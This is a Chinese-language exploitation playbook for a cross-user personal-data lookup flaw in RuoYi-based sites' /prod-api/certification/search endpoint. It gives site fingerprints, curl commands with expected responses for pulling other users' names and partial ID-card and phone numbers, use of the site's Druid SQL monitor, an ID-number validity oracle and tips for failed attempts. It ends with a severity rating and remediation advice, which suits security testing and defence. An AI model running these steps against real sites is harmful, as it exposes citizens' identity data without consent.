# /prod-api/certification/search 跨用户实名检索（零归属校验）

## 0. 适用指纹
- RuoYi/若依 前后端分离：`GET /prod-api/captchaImage` 回 JSON、登录 `POST /prod-api/login` 的 `data` 直接是 184B HS512 JWT、业务前缀 `/prod-api/`
- 同站常有 Druid 监控台（`/prod-api/druid/`）可用于 SQL 侧 1:1 归因

## 1. 前置（缺一不可）
- **任意有效会员 JWT**：注册即得，无需实名、无需订单/地址/银行卡（注册链通常开放）
- **已知目标的姓名 + 完整 18 位身份证号**（这是“校验型读取”，不是全表遍历；不得用真实公民信息做批量核验）
- `curl -sk --noproxy '*'` 直连（该类站点走平台代理会 TLS 断裂 → 000 假阴性）

## 2. 复现（四步）

```bash
H='https://<host>'

# ⓪ 登录拿 JWT（RuoYi 风格 data 直接就是 JWT）
curl -sk --noproxy '*' -X POST "$H/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"<自建手机号>","password":"<口令>"}' -o login.json -w '%{http_code} %{size_download}\n'
# 期望 200 / 227B，data = 184B JWT

# ① 自证本账号没有任何实名行（读到的数据必为他人）
curl -sk --noproxy '*' "$H/prod-api/certification/detail" -H "Authorization: Bearer $T"
# 期望 200 / 45B {"code":200,"msg":"操作成功","data":null}

# ② 参数契约（逐步试，每步都是 200 只变提示）
#   {"name":"X"}  → 45B "查询类型不能为空"
#   {"name":""}   → 39B "姓名不能为空"
#   {"name":"张"} → 48B "身份证号码不能为空"
#   ⇒ 三个必填：name / idCard / type（queryType、searchType 均不被接受）

# ③ 主判据：跨用户读取
curl -sk --noproxy '*' -X POST "$H/prod-api/certification/search" \
  -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"name":"<姓名>","idCard":"<完整18位>","type":1}'
# 期望 200 / 96B
# {"code":200,"msg":"操作成功","data":{"name":"<同名>","idCard":"<后6位>","phone":"<后6位>"}}

# ④ 存在性对照（防“无差别回显”误判）
#   错身份证 → 200/66B {"code":500,"msg":"身份证信息错误，请检查","data":null}
#   错姓名   → 200/45B data:null
```

## 3. 决定性归因：看服务端 SQL，不看响应猜
用同站 Druid（默认口令验证属于另一条，见配套条目）拉 `sql-NN.json`，命中该接口的 FULL SQL 形如：

```sql
SELECT SUBSTRING(a.id_card, ?) AS id_card, a.name
     , SUBSTRING(b.phone, ?)   AS phone
FROM user_certification a
INNER JOIN user b ON a.id = b.id
WHERE a.id_card = ? AND a.name = ?
LIMIT ?
```

判据：
- **WHERE 只有 `id_card` + `name`，没有任何 `id / uid / user_id` 与会话主体绑定** ⇒ 跨用户读取是设计如此，不是“被绕过”。
- `FetchRowCount` 随成功率增长、`ErrorCount=0` ⇒ 真实查库执行。
- 响应只回后 6 位，正是两个 `SUBSTRING` 占位符所致；Service 层未补列 ⇒ 该接口可读列上限 = `name` + `idCard` 后 6 位 + `phone` 后 6 位。

## 4. 影响与定级
- 成立：任意普通会员可跨用户读取他人实名档案的三列（姓名 + 身份证后 6 位 + 手机号后 6 位），无需知道对方 uid。
- 附加：身份证错误与“成功但 data:null”可区分 ⇒ 零成本 `idCard` 有效性/占用 oracle。
- 局限（如实）：需要已知“姓名 + 完整身份证”作为输入，属**校验型读取**而非全表导出；不能单独遍历全库。定 high（跨用户 PII 读面 + 校验型 oracle），不要写成“拖库”。

## 5. 失败时的常见原因
1. 回 51B「登录过期」→ 无 token 或 token 失效；该接口需任意会员身份（不是完全匿名）。
2. 一直回「查询类型不能为空」→ 字段名必须是 `type`，`queryType`/`searchType` 都不认。
3. 回 `data:null` → 姓名与身份证不匹配；回「身份证信息错误」→ 格式/校验位错误。
4. 回 500 无业务文案 → 可能缺 `Content-Type: application/json`，或网关把请求吃掉。
5. 走代理 → 000/TLS 断链，全部结论作废。

## 6. 修复方向
- 该接口不应开放给普通会员；若业务确需“核验”，改为服务端限定场景（如本人补充认证）并在 WHERE 强制 `id = 当前会话主体`。
- 响应只应返回布尔核验结果，禁止回吐任何字段（哪怕是后 6 位）。
- 对 `certification/*` 全族加统一鉴权与调用审计、按主体限速。